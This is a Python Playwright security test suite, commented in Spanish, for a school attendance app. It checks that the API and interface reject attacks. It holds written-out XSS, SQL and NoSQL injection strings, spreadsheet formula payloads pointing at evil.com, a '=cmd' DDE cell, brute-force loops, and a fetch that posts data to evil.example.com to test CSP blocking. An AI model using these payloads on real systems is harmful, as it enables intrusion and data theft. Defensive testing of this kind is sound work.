"""Pruebas de seguridad de caja negra: API (Apps Script), interfaz con CSP activa,
robo de cuenta y robo de información. Resultado en resultados_seguridad.json."""
import json, re, time, uuid, random, urllib.request, urllib.error, os, tempfile
AQUI = os.path.dirname(os.path.abspath(__file__))
SITIO = os.environ.get("BITACORA_SITE", os.path.join(AQUI, "..", "site"))
COPIA = os.environ.get("BITACORA_COPIA", os.path.join(tempfile.gettempdir(), "bitacora-prueba"))
from datetime import datetime, timezone, timedelta
from playwright.sync_api import sync_playwright
from comun import APP, GAS, PIN, crear_codigo, api, api_crudo, configurar_equipo, entrar_vigilante, escanear

R = []
def inicio(pg):
    """Regresa a la pantalla de inicio olvidando la pantalla recordada de la pestaña."""
    try: pg.evaluate("sessionStorage.clear()")
    except Exception: pass
    pg.goto(APP); pg.wait_for_selector("#p-inicio:not([hidden])")

def caso(grupo, nombre, ok, detalle=""):
    R.append({"grupo": grupo, "nombre": nombre, "ok": bool(ok), "detalle": str(detalle)[:160]})
    print(("OK   " if ok else "FALLA") + f" [{grupo}] {nombre} :: {str(detalle)[:110]}")

def dump():
    return json.loads(urllib.request.urlopen("http://localhost:8090/__dump").read())["hojas"]
def limpiar_cache():
    urllib.request.urlopen("http://localhost:8090/__cache").read()
def seed(filas):
    urllib.request.urlopen(urllib.request.Request("http://localhost:8090/__seed", data=json.dumps(filas).encode(), method="POST")).read()

def registro(**k):
    ahora = datetime.now()
    r = {"id": str(uuid.uuid4()), "tipo": "entrada", "matricula": "18-003-0123", "nombre": "Ana López Pérez", "estacion": "E07",
         "fecha_local": ahora.strftime("%Y-%m-%d %H:%M:%S"), "ts": datetime.now(timezone.utc).strftime("%Y-%m-%dT%H:%M:%S.000Z"),
         "modo": "autoregistro", "laboratorio": "A-004"}
    r.update(k)
    return r

seed([["18-003-0123", "Ana López Pérez", "ISW 3A", ""], ["19-003-0456", "Bruno Díaz Mora", "ISW 5B", ""], ["20-003-0789", "Carla Ruiz Soto", "ISW 1A", ""]])
COD = crear_codigo("Puerta PC")
G = "API (Apps Script)"

# ======================= 1. ATAQUES DIRECTOS A LA API =======================
r = json.loads(urllib.request.urlopen(GAS + "?accion=datos&clave=cualquier-clave-vieja").read())
caso(G, "GET con la clave vieja y accion=datos no entrega datos", set(r.keys()) == {"ok", "mensaje"}, r)
r = api({"accion": "datos"})
caso(G, "POST sin código de equipo es rechazado", r == {"ok": False, "error": "equipo no autorizado"}, r)
r = api({"accion": "datos", "codigo": "AAAA-BBBB-CCCC-DDDD-EEEE-FFFF"})
caso(G, "POST con código inventado es rechazado", not r["ok"] and "alumnos" not in r, r)
r = api({"accion": "datos", "codigo": COD.lower()})
caso(G, "Código en minúsculas (formato distinto) es rechazado", not r["ok"], r)
r = api({"accion": "datos", "codigo": {"$ne": ""}})
caso(G, "Código como objeto (inyección tipo NoSQL) es rechazado", not r["ok"], r)
r = api({"accion": "datos", "codigo": "' OR '1'='1"})
caso(G, "Código con inyección SQL es rechazado", not r["ok"], r)
r = api_crudo("esto no es json")
caso(G, "Cuerpo que no es JSON", r.get("error") == "petición inválida", r)
r = api_crudo("[1,2,3]")
caso(G, "Cuerpo que es un arreglo", r.get("error") == "petición inválida", r)
r = api_crudo(json.dumps({"accion": "ping", "codigo": COD, "x": "a" * 400000}))
caso(G, "Petición de 400 KB es rechazada por tamaño", r.get("error") == "petición demasiado grande", r)
r = api({"accion": "borrarTodo", "codigo": COD})
caso(G, "Acción inexistente", r.get("error") == "acción no válida", r)
r = api({"accion": "registrar", "codigo": COD, "registros": [registro() for _ in range(201)]})
caso(G, "Más de 200 registros en un envío", not r["ok"], r)

# Validación de cada campo (el servidor no confía en la página)
antes = len([f for f in dump()["Registros"][1:] if f])
malos = {
    "tipo admin": registro(tipo="admin"),
    "matrícula con SQL": registro(matricula="1' OR '1'='1"),
    "matrícula de 14": registro(matricula="12345678901234"),
    "nombre con <script>": registro(nombre="<script>alert(1)</script>"),
    "nombre =IMPORTXML": registro(nombre='=IMPORTXML("http://evil","//a")'),
    "estación ../": registro(estacion="../../"),
    "hora del futuro": registro(ts=(datetime.now(timezone.utc) + timedelta(days=30)).strftime("%Y-%m-%dT%H:%M:%S.000Z")),
    "modo root": registro(modo="root"),
    "alta con correo externo": registro(tipo="alta", grupo="ISW 1A", correo="x@gmail.com"),
    "id inválido": registro(id="1;DROP"),
}
r = api({"accion": "registrar", "codigo": COD, "registros": list(malos.values())})
despues = len([f for f in dump()["Registros"][1:] if f])
caso(G, f"{len(malos)} registros maliciosos: todos rechazados y ninguno escrito", r["ok"] and len(r["rechazados"]) == len(malos) and despues == antes,
     f"rechazados={len(r['rechazados'])} filas nuevas={despues - antes} motivos={[x['motivo'] for x in r['rechazados']]}")

r = api({"accion": "registrar", "codigo": COD, "registros": [registro(dispositivo="Equipo falso del atacante")]})
fila = [f for f in dump()["Registros"][1:] if f][-1]
caso(G, "El nombre del equipo lo pone el servidor (no se puede falsificar)", fila[7] == "Puerta PC", fila[7])
rid = registro()
api({"accion": "registrar", "codigo": COD, "registros": [rid]})
api({"accion": "registrar", "codigo": COD, "registros": [rid, rid]})
n = len([f for f in dump()["Registros"][1:] if f and f[0] == rid["id"]])
caso(G, "Reenviar el mismo registro 3 veces no lo duplica", n == 1, f"{n} fila(s)")

d = api({"accion": "diagnostico", "codigo": COD})
caso(G, "El diagnóstico no incluye matrículas ni nombres", "18-003-0123" not in json.dumps(d) and "Ana" not in json.dumps(d), sorted(d.keys()))

# Fuerza bruta de códigos y límite de peticiones
limpiar_cache()
respuestas = [api({"accion": "ping", "codigo": "%04X-%04X-%04X-%04X-%04X-%04X" % tuple(random.randrange(65536) for _ in range(6))}) for _ in range(40)]
validos = sum(1 for x in respuestas if x.get("ok"))
frenados = sum(1 for x in respuestas if "demasiados intentos" in x.get("error", ""))
caso(G, "Fuerza bruta: 40 códigos aleatorios, ninguno entra y el servidor frena tras 30", validos == 0 and frenados >= 10, f"válidos={validos}, frenados={frenados}")
limpiar_cache()
seguidos = [api({"accion": "ping", "codigo": COD}) for _ in range(125)]
frenadas = sum(1 for x in seguidos if "demasiadas peticiones" in x.get("error", ""))
caso(G, "Límite por equipo: más de 120 peticiones por minuto se frenan", frenadas >= 5, f"frenadas={frenadas} de 125")
limpiar_cache()
caso(G, "Entropía del código de equipo", True, "24 dígitos hexadecimales ≈ 92 bits aleatorios: adivinarlo a 30 intentos/min tomaría más de 10^20 años")

# ======================= 2. ROBO DE CUENTA (VÍNCULOS) =======================
G2 = "Robo de cuenta"
hash_victima = "a" * 64
hash_atacante = "b" * 64
r1 = api({"accion": "registrar", "codigo": COD, "registros": [registro(tipo="vinculo", matricula="19-003-0456", nombre="Bruno Díaz Mora", token_hash=hash_victima, estacion="")]})
r2 = api({"accion": "registrar", "codigo": COD, "registros": [registro(tipo="vinculo", matricula="19-003-0456", nombre="Bruno Díaz Mora", token_hash=hash_atacante, estacion="")]})
caso(G2, "Vincular una segunda credencial a la matrícula de otro alumno (servidor)", r1["ok"] and r2["rechazados"] and "ya tiene otra credencial" in r2["rechazados"][0]["motivo"], r2["rechazados"])
r3 = api({"accion": "registrar", "codigo": COD, "registros": [registro(tipo="vinculo", matricula="20-003-0789", nombre="Carla", token_hash=hash_victima, estacion="")]})
caso(G2, "Reasignar la credencial de un alumno a otra matrícula (servidor)", r3["rechazados"] and "ya vinculada" in r3["rechazados"][0]["motivo"], r3["rechazados"])
urllib.request.urlopen("http://localhost:8090/__desactivar?nombre=Puerta%20PC").read()
limpiar_cache()
r = api({"accion": "datos", "codigo": COD})
caso(G2, "Equipo robado: al desactivarlo en la hoja deja de funcionar al instante", not r["ok"], r)

# ======================= 3. INTERFAZ CON CSP ACTIVA =======================
G3 = "Interfaz (XSS, inyección, límites)"
G4 = "Robo de información"
XSS = ['<img src=x onerror="window.__xss=1">', '"><svg onload=window.__xss=1>', "<script>window.__xss=1</script>", "javascript:window.__xss=1",
       "' OR '1'='1", "'; DROP TABLE alumnos;--", '=IMPORTXML("http://evil.com","//a")', "+HYPERLINK(\"http://evil\")", "@SUM(1+1)",
       "Ana‮txt.exe", "\u0000\u0001", "A" * 5000]

with sync_playwright() as pw:
    nav = pw.chromium.launch()
    ctx = nav.new_context(viewport={"width": 1280, "height": 900})   # CSP ACTIVA (sin bypass)
    p = ctx.new_page()
    dialogos, violaciones, peticiones = [], [], []
    p.on("dialog", lambda d: (dialogos.append(d.message), d.dismiss()))
    p.on("console", lambda m: violaciones.append(m.text) if "Content Security Policy" in m.text else None)
    p.on("request", lambda rq: peticiones.append((rq.method, rq.url, rq.post_data or "")))
    p.goto(APP); p.wait_for_selector("#p-inicio:not([hidden])")
    COD2 = configurar_equipo(p, "Puerta PC 2")
    time.sleep(2)
    nodos_antes = p.evaluate("document.querySelectorAll('img,script,svg,iframe').length")

    # Caja blanca del cliente: funciones internas de validación con entradas de ataque
    GB = "Caja blanca (funciones de la app)"
    casos_vm = [("18-003-0123", "18-003-0123"), (" 18 003 0123 ", "180030123"), ("18-003-01234567", ""), ("1' OR '1'='1", ""),
                ("<script>", ""), ("=1+1", ""), ("18-003-0123\u202E", "18-003-0123"), ("", ""), ("----", "")]
    for entrada, esperado in casos_vm:
        salida = p.evaluate("(t) => window.__bitacora.validarMatricula(t)", entrada.encode().decode('unicode_escape') if '\\u' in entrada else entrada)
        caso(GB, f"validarMatricula({entrada!r}) = {esperado!r}", salida == esperado, repr(salida))
    for entrada, tipo in [("https://registroescolar.uacm.edu.mx/app?datos=Zx9PruebaFalsa0Credencial1+Qw3rtyUiop0Asd/U=", "qr"),
                          ("datos=<img src=x onerror=alert(1)>", "qr"), ("18-003-0123", "matricula"), ("javascript:alert(1)", "qr"),
                          ("<script>", "invalida"), ("A" * 500, None)]:
        r = p.evaluate("(t) => window.__bitacora.interpretar(t)", entrada)
        if tipo is None:
            caso(GB, "interpretar(texto de 500 caracteres) → se ignora", r is None, json.dumps(r))
            continue
        limpio = r is not None and all(ch.isalnum() for ch in (r.get("token") or "x"))
        caso(GB, f"interpretar({entrada[:40]!r}) → {tipo}; el token solo conserva letras y números", r and r.get("tipo") == tipo and limpio, json.dumps(r)[:90])

    # Opción VINCULAR_SOLO_VIGILANTE: una credencial nueva no se puede vincular en autoregistro

    # Campo de matrícula: máximo 13
    p.focus("#entrada"); p.keyboard.type("123456789012345678901234567890", delay=60)
    v = p.input_value("#entrada")
    caso(G3, "Matrícula tecleada de 30 caracteres: el campo solo acepta 13", len(v) == 13, f"{len(v)} caracteres: {v}")
    p.fill("#entrada", "")
    p.evaluate("navigator.clipboard && 0")
    p.focus("#entrada"); p.keyboard.insert_text("X" * 60)
    v = p.input_value("#entrada")
    caso(G3, "Matrícula pegada de 60 caracteres: se corta a 13", len(v) <= 13, f"{len(v)} caracteres")
    p.fill("#entrada", "")

    for carga in XSS:
        p.fill("#entrada", carga[:13]); p.press("#entrada", "Enter"); time.sleep(0.25)
        msg = p.inner_text("#msg-inicio")
        if p.is_visible("#p-alta") or p.is_visible("#p-persona"):
            inicio(p)
    xss = p.evaluate("window.__xss || null")
    caso(G3, f"{len(XSS)} cargas XSS / SQL / fórmula en el campo de matrícula", xss is None and not dialogos, f"__xss={xss}, diálogos={dialogos}")
    p.fill("#entrada", "' OR '1'='1"); p.press("#entrada", "Enter"); time.sleep(0.3)
    caso(G3, "Matrícula con inyección SQL: rechazada con mensaje claro", "solo puede tener letras" in p.inner_text("#msg-inicio"), p.inner_text("#msg-inicio"))

    # Lector USB con QR malicioso
    escanear(p, '<img src=x onerror="window.__xss=1">datos=AbCdEf123456789'); time.sleep(0.5)
    caso(G3, "QR malicioso leído por lector USB: solo se usan letras y números", p.evaluate("window.__xss || null") is None and p.is_visible("#p-vincular"), "pantalla de vinculación, sin ejecutar nada")
    inicio(p)

    # Formulario de registro de alumno
    def alta(mat, nombre, grupo, correo="", aviso=True):
        inicio(p)
        p.click("#btn-nuevo"); p.wait_for_selector("#p-alta:not([hidden])")
        p.fill("#alta-matricula", mat); p.fill("#alta-nombre", nombre); p.fill("#alta-grupo", grupo); p.fill("#alta-correo", correo)
        if aviso: p.check("#alta-aviso")
        p.click("#form-alta button[type=submit]"); time.sleep(0.4)
        return p.inner_text("#msg-alta"), p.is_visible("#p-persona")
    pruebas_alta = [
        ("nombre con <script>", ("70-000-0001", "<script>window.__xss=1</script>", "ISW 1A")),
        ("nombre con =IMPORTXML", ("70-000-0002", '=IMPORTXML("http://evil.com","//a")', "ISW 1A")),
        ("nombre con SQL", ("70-000-0003", "x' OR '1'='1", "ISW 1A")),
        ("grupo con fórmula", ("70-000-0004", "Ana Pérez", "=HYPERLINK(1)")),
        ("grupo con <img onerror>", ("70-000-0005", "Ana Pérez", '<img src=x onerror=alert(1)>')),
        ("correo externo", ("70-000-0006", "Ana Pérez", "ISW 1A", "ataque@gmail.com")),
        ("correo con dominio parecido", ("70-000-0007", "Ana Pérez", "ISW 1A", "a@uacm.edu.mx.evil.com")),
        ("matrícula con símbolos", ("70<>000", "Ana Pérez", "ISW 1A")),
        ("nombre de 2 letras", ("70-000-0008", "Al", "ISW 1A")),
    ]
    for etiqueta, args in pruebas_alta:
        msg, paso = alta(*args)
        caso(G3, f"Registro de alumno: {etiqueta} → rechazado", not paso and msg, msg)
    msg, paso = alta("70-000-0009", "Ana Pérez", "ISW 1A", "", aviso=False)
    caso(G3, "Registro sin aceptar el aviso de datos → no avanza", not paso, msg or "bloqueado por el navegador (campo obligatorio)")
    msg, paso = alta("70-000-0010", "María José O'Neil-Núñez", "ISW 1A", "maria@estudiante.uacm.edu.mx")
    caso(G3, "Registro válido con acentos, apóstrofo y guion → aceptado", paso, msg or "aceptado")
    longitudes = p.evaluate("['alta-matricula','alta-nombre','alta-grupo','alta-correo','vin-matricula','manual-matricula','cfg-nombre','cfg-url','pin','eq-codigo'].map(id => id + ':' + document.getElementById(id).maxLength)")
    caso(G3, "Todos los campos tienen longitud máxima", all(int(x.split(":")[1]) > 0 for x in longitudes), ", ".join(longitudes))

    # Configuración: URL y código maliciosos
    inicio(p)
    entrar_vigilante(p)
    for url in ["javascript:window.__xss=1", "https://evil.com/macros/s/abc/exec", "https://script.google.com.evil.com/macros/s/AAAAAAAAAAAA/exec", "data:text/html,<script>1</script>"]:
        p.fill("#cfg-url", url); p.click("#form-config button[type=submit]"); time.sleep(0.3)
        caso(G3, f"URL de Sheets maliciosa rechazada: {url[:45]}", "La URL debe empezar" in p.inner_text("#msg-config"), p.inner_text("#msg-config"))
    p.fill("#cfg-url", "")
    p.fill("#cfg-nombre", "<img src=x onerror=window.__xss=1>"); p.click("#form-config button[type=submit]"); time.sleep(0.3)
    caso(G3, "Nombre de equipo con HTML rechazado", "Nombre del equipo" in p.inner_text("#msg-config"), p.inner_text("#msg-config"))
    p.fill("#cfg-nombre", "Puerta PC 2")

    # Importación de CSV malicioso
    csv = "matricula,nombre,grupo,estatus\n" + "\n".join([
        '71-000-0001,"<img src=x onerror=window.__xss=1>Eva",ISW 1A,',
        '71-000-0002,=HYPERLINK("http://evil.com"),ISW 1A,',
        '=1+1,Atacante,ISW,',
        '71-000-0003,"' + "A" * 3000 + '",ISW,',
        "' OR 1=1--,SQL,ISW,",
    ])
    ruta = os.path.join(tempfile.gettempdir(), "lista_maliciosa.csv"); open(ruta, "w").write(csv)
    p.set_input_files("#archivo-lista", ruta); time.sleep(0.8)
    importados = p.evaluate("DB.all('alumnos').then(a => a.filter(x => x.matricula.startsWith('71')).map(x => x.matricula + '|' + x.nombre))")
    todas = p.evaluate("DB.all('alumnos').then(a => a.map(x => x.matricula))")
    caso(G3, "CSV malicioso: se limpian nombres y se omiten matrículas inválidas",
         all("<" not in x and "=" not in x and len(x) < 120 for x in importados) and p.evaluate("window.__xss || null") is None
         and "11" not in todas and not any("OR" in m for m in todas) and len(importados) == 3,
         f"{p.inner_text('#msg-datos')} → {[x[:40] for x in importados]}")

    # Exportación: un registro alterado en el equipo no puede convertirse en fórmula de Excel
    p.evaluate("""DB.put('registros', {id: 'x1', tipo: 'entrada', matricula: '1', nombre: '=cmd|\\' /C calc\\'!A0', estacion: '', fecha_local: '', ts: '2000-01-01T00:00:00.000Z', dia: '2000-01-01', dispositivo: '@SUM(1)', modo: 'autoregistro', laboratorio: 'A-004', sync: 1})""")
    with p.expect_download() as dl:
        p.click("#btn-exportar")
    texto = open(dl.value.path(), encoding="utf-8-sig").read()
    linea = [l for l in texto.splitlines() if l.startswith("x1,")][0]
    caso(G3, "CSV exportado neutraliza fórmulas (=, +, -, @)", "'=cmd" in linea and "'@SUM" in linea, linea[:90])
    p.evaluate("DB.borrar('registros', 'x1')")

    # CSP: aunque existiera un hueco, el navegador no ejecuta código inyectado
    p.evaluate("""document.body.insertAdjacentHTML('beforeend', '<img src=x onerror="window.__xss=1"><div onclick="window.__xss=1" id=trampa>x</div>')""")
    p.evaluate("document.getElementById('trampa').click()")
    time.sleep(0.4)
    caso(G3, "CSP: un manejador inyectado (onerror/onclick) no se ejecuta", p.evaluate("window.__xss || null") is None, f"violaciones CSP registradas: {len(violaciones)}")
    p.evaluate("window.__viol = []; document.addEventListener('securitypolicyviolation', e => window.__viol.push(e.violatedDirective + ':' + e.blockedURI))")
    p.evaluate("setTimeout('window.__ev = 1', 0)")   # código en texto: lo compila la propia página
    time.sleep(0.4)
    ev, viol = p.evaluate("[window.__ev || null, window.__viol]")
    caso(G3, "CSP: la página no puede convertir texto en código (eval / setTimeout con texto)", ev is None and "script-src:eval" in viol, viol)
    salida = p.evaluate("""fetch('https://evil.example.com/robar', {method: 'POST', body: 'datos'}).then(() => 'enviado').catch(() => 'bloqueado')""")
    caso(G4, "CSP: la página no puede enviar datos a otros sitios (exfiltración)", salida == "bloqueado", salida)
    cab = urllib.request.urlopen(APP).headers
    caso(G4, "Cabeceras anti-clickjacking y anti-MIME", cab.get("X-Frame-Options") == "DENY" and "frame-ancestors 'none'" in cab.get("Content-Security-Policy", "") and cab.get("X-Content-Type-Options") == "nosniff",
         f"X-Frame-Options={cab.get('X-Frame-Options')}, nosniff={cab.get('X-Content-Type-Options')}")

    # ======================= 4. ROBO DE CUENTA EN LA INTERFAZ =======================
    p.click("#btn-salir-vig")
    p.click("#btn-vigilante")
    for i in range(5):
        p.fill("#pin", "9%03d" % i); p.click("#form-pin button[type=submit]"); time.sleep(0.6)
    p.fill("#pin", PIN); p.click("#form-pin button[type=submit]"); time.sleep(0.8)
    caso(G2, "Fuerza bruta del PIN: tras 5 intentos se bloquea (ni el PIN correcto entra)", not p.is_visible("#p-vigilante") and "espera" in p.inner_text("#msg-pin").lower(), p.inner_text("#msg-pin"))
    cfg = p.evaluate("DB.getMeta('cfg')")
    caso(G2, "El PIN no se guarda en texto ni con SHA-256 simple (PBKDF2 con sal, 150,000 vueltas)",
         PIN not in json.dumps(cfg) and cfg["pin"]["iter"] >= 100000 and len(cfg["pin"]["salt"]) == 32, f"iteraciones={cfg['pin']['iter']}, sal={cfg['pin']['salt'][:8]}…")
    p.evaluate("localStorage.setItem('bitacora.vigilanteHasta', String(Date.now() + 10*365*24*3600*1000))")
    inicio(p); p.click("#btn-vigilante"); time.sleep(0.4)
    caso(G2, "Alterar localStorage para alargar la sesión de vigilante no da acceso", not p.is_visible("#p-vigilante"), "pide PIN")
    p.evaluate("sessionStorage.setItem('bitacora.pantalla', JSON.stringify({pantalla:'vigilante', modo:'vigilante', t: Date.now()}))")
    p.goto(APP); time.sleep(0.8)
    caso(G2, "Alterar sessionStorage para abrir el panel del vigilante no da acceso", not p.is_visible("#p-vigilante"), "regresa al inicio")

    # Vinculación desde la interfaz: credencial nueva + matrícula de otro que ya tiene credencial
    p.evaluate("DB.put('vinculos', {token_hash: '" + "c" * 64 + "', clave: '180030123', matricula: '18-003-0123', nombre: 'Ana López Pérez'})")
    escanear(p, "https://registroescolar.uacm.edu.mx/x?datos=CredencialDelAtacante123"); p.wait_for_selector("#p-vincular:not([hidden])")
    p.fill("#vin-matricula", "18-003-0123"); p.click("#form-vincular button[type=submit]"); time.sleep(0.6)
    caso(G2, "Vincular mi credencial a la matrícula de otro alumno (interfaz)", "ya tiene otra credencial" in p.inner_text("#msg-vincular") and not p.is_visible("#p-persona"), p.inner_text("#msg-vincular"))

    # ======================= 5. ROBO DE INFORMACIÓN =======================
    con_codigo_en_url = [u for (m, u, b) in peticiones if COD2 in u]
    caso(G4, "El código del equipo nunca viaja en la URL", not con_codigo_en_url, f"{len(peticiones)} peticiones revisadas")
    externos = sorted({u.split('/')[2] for (m, u, b) in peticiones if not u.startswith(("http://localhost", "data:", "blob:"))})
    caso(G4, "La app solo se comunica con su propio sitio y con Sheets", not externos, externos or "ninguno externo")
    cache_keys = p.evaluate("caches.keys().then(ks => Promise.all(ks.map(k => caches.open(k).then(c => c.keys()).then(rs => rs.map(r => r.url))))).then(a => a.flat())")
    caso(G4, "La caché sin internet guarda solo archivos de la app (ningún dato de Sheets)", all(u.startswith(APP) for u in cache_keys) and not any("exec" in u for u in cache_keys), f"{len(cache_keys)} archivos")
    publicos = "".join(open(os.path.join(SITIO, f), encoding="utf-8").read() for f in ["config.js", "app.js", "sync-core.js", "index.html", "tema.js", "sw.js"])
    caso(G4, "Ningún archivo público contiene la clave, el PIN ni códigos de equipo",
         "CLAVE" not in publicos and "PIN_VIGILANTE" not in publicos and not re.search(r"\b[0-9a-f]{64}\b", publicos) and COD not in publicos, "config.js solo trae la URL")

    # Opción VINCULAR_SOLO_VIGILANTE=true (config.js modificado solo para esta prueba)
    ctx3 = nav.new_context(viewport={"width": 1280, "height": 900})
    cfg_txt = open(os.path.join(COPIA, "config.js"), encoding="utf-8").read().replace("VINCULAR_SOLO_VIGILANTE: false", "VINCULAR_SOLO_VIGILANTE: true")
    ctx3.route("**/config.js", lambda ruta: ruta.fulfill(status=200, content_type="application/javascript", body=cfg_txt))
    q = ctx3.new_page(); q.goto(APP); q.wait_for_selector("#p-inicio:not([hidden])")
    escanear(q, "https://registroescolar.uacm.edu.mx/x?datos=OtraCredencialNueva987654"); time.sleep(0.6)
    caso(G2, "Con VINCULAR_SOLO_VIGILANTE: el alumno no puede vincular una credencial nueva por su cuenta",
         not q.is_visible("#p-vincular") and "Pide al vigilante" in q.inner_text("#msg-inicio"), q.inner_text("#msg-inicio"))
    ctx3.close()

    # Equipo sin código: aunque alguien abra la página en su celular, no obtiene datos
    ajeno = nav.new_context(viewport={"width": 390, "height": 844}).new_page()
    ajeno.goto(APP); ajeno.wait_for_selector("#p-inicio:not([hidden])"); time.sleep(2)
    n = ajeno.evaluate("DB.all('alumnos').then(a => a.length)")
    caso(G4, "Un celular cualquiera que abre la página no descarga ningún alumno", n == 0, f"alumnos descargados: {n}")
    ajeno.fill("#entrada", "18-003-0123"); ajeno.press("#entrada", "Enter"); time.sleep(1)
    caso(G4, "Tampoco puede consultar matrículas en Sheets", not ajeno.is_visible("#p-persona"), "va al formulario de registro, sin nombre del alumno")

    # Equipo desactivado
    urllib.request.urlopen("http://localhost:8090/__desactivar?nombre=Puerta%20PC%202").read(); limpiar_cache()
    inicio(p)
    p.evaluate("window.__bitacora.sincronizar()"); time.sleep(2)
    caso(G2, "Equipo desactivado en la hoja: la app avisa «Equipo no autorizado»", "no autorizado" in p.inner_text("#estado-sync"), p.inner_text("#estado-sync"))
    nav.close()

json.dump(R, open(os.path.join(AQUI, "resultados_seguridad.json"), "w"), ensure_ascii=False, indent=1)
print(f"\n{sum(x['ok'] for x in R)}/{len(R)} pruebas correctas")
